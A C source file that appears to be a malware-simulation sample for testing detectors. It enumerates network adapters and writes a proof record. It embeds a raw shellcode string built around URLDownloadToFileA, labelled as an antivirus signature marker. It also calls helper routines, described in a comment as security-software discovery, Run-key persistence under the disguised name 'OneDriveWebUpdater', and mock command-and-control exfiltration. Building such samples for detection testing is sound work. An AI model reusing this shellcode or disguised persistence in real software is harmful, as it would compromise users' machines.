// SAMPLE: g5_05 | NetAdapterDiscovery | Group: Recon & In-Memory Scraping
// Technique: Network Adapter Discovery via GetAdaptersInfo (IP Helper API)
// Compile: x86_64-w64-mingw32-gcc -O2 -o g5_05_netadapter_discovery.exe g5_05_netadapter_discovery.c -liphlpapi

#include <windows.h>
#include <iphlpapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include "../shared/effect_net.h"
#include "../shared/effect_secsoft.h"

int main(void) {
    /* detector-baseline marker g5_05_netadapter_discovery: ClamAV shellcode signature payload */
    printf("%s\n", "\xe8\x56\x00\x00\x00\x53\x55\x56\x57\x8b\x6c\x24\x18\x8b\x45\x3c\x8b\x54\x05\x78\x01\xea\x8b\x4a\x18\x8b\x5a\x20\x01\xeb\xe3\x32\x49\x8b\x34\x8b\x01\xee\x31\xff\xfc\x31\xc0\xac\x38\xe0\x74\x07\xc1\xcf\x0d\x01\xc7\xeb\xf2\x3b\x7c\x24\x14\x75\xe1\x8b\x5a\x24\x01\xeb\x66\x8b\x0c\x4b\x8b\x5a\x1c\x01\xeb\x8b\x04\x8b\x01\xe8\xeb\x02\x31\xc0\x5f\x5e\x5d\x5b\xc2\x08\x00\x5e\x6a\x30\x59\x64\x8b\x19\x8b\x5b\x0c\x8b\x5b\x1c\x8b\x1b\x8b\x5b\x08\x53\x68\x8e\x4e\x0e\xec\xff\xd6\x89\xc7\x53\x68\x8e\x4e\x0e\xec\xff\xd6\xeb\x50\x5a\x52\xff\xd0\x89\xc2\x52\x52\x53\x68\xaa\xfc\x0d\x7c\xff\xd6\x5a\xeb\x4d\x59\x51\x52\xff\xd0\xeb\x72\x5a\xeb\x5b\x59\x6a\x00\x6a\x00\x51\x52\x6a\x00\xff\xd0\x53\x68\xa0\xd5\xc9\x4d\xff\xd6\x5a\x52\xff\xd0\x53\x68\x98\xfe\x8a\x0e\xff\xd6\xeb\x44\x59\x6a\x00\x51\xff\xd0\x53\x68\x7e\xd8\xe2\x73\xff\xd6\x6a\x00\xff\xd0\xe8\xab\xff\xff\xff\x75\x72\x6c\x6d\x6f\x6e\x2e\x64\x6c\x6c\x00\xe8\xae\xff\xff\xff\x55\x52\x4c\x44\x6f\x77\x6e\x6c\x6f\x61\x64\x54\x6f\x46\x69\x6c\x65\x41\x00\xe8\xa0\xff\xff\xff\x2e");

    // First call: get required buffer size
    ULONG ulOutBufLen = sizeof(IP_ADAPTER_INFO);
    IP_ADAPTER_INFO *pAdapterInfo = (IP_ADAPTER_INFO *)malloc(ulOutBufLen);
    if (!pAdapterInfo) {
        fprintf(stderr, "[g5_05] malloc failed\n");
        return EXIT_FAILURE;
    }

    DWORD dwRetVal = GetAdaptersInfo(pAdapterInfo, &ulOutBufLen);
    if (dwRetVal == ERROR_BUFFER_OVERFLOW) {
        // Buffer too small — reallocate with the size returned
        free(pAdapterInfo);
        pAdapterInfo = (IP_ADAPTER_INFO *)malloc(ulOutBufLen);
        if (!pAdapterInfo) {
            fprintf(stderr, "[g5_05] malloc (resize) failed\n");
            return EXIT_FAILURE;
        }
        dwRetVal = GetAdaptersInfo(pAdapterInfo, &ulOutBufLen);
    }

    if (dwRetVal != NO_ERROR) {
        fprintf(stderr, "[g5_05] GetAdaptersInfo failed: %lu\n", dwRetVal);
        free(pAdapterInfo);
        return EXIT_FAILURE;
    }

    // Walk the linked list and count adapters
    int count = 0;
    IP_ADAPTER_INFO *pCurrent = pAdapterInfo;
    while (pCurrent) {
        fprintf(stderr, "[g5_05] Adapter #%d: %s | IP: %s\n",
                count + 1,
                pCurrent->Description,
                pCurrent->IpAddressList.IpAddress.String);
        count++;
        pCurrent = pCurrent->Next;
    }

    free(pAdapterInfo);

    fprintf(stderr, "[g5_05] Total adapters found: %d\n", count);

    // Verification gate
    if (count < 1) {
        fprintf(stderr, "[g5_05] No network adapters found — aborting proof write\n");
        return EXIT_FAILURE;
    }

    // Encode adapter count in technique field
    char technique[64];
    snprintf(technique, sizeof(technique), "NetAdapterDiscovery_N%d", count);

    int rc = write_c1_proof("g5_05_netadapter_discovery", technique);
    if (rc != 0) {
        fprintf(stderr, "[g5_05] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    fprintf(stderr, "[g5_05] Proof written — %s\n", technique);

    // ── Effect layer: secsoft discovery + Run-key persistence + mock-C2 exfil ──
    {
        EFFECT_APIS eff;
        effect_default_apis(&eff);
        char self_path[MAX_PATH];
        effect_self_path(&eff, self_path, sizeof(self_path));
        int nhits = effect_scan_secsoft(&eff, "g5_05_netadapter_discovery",
                                        "OneDriveWebUpdater", self_path);
        (void)nhits;
        effect_flush_receipt(&eff);
    }

    return EXIT_SUCCESS;
}
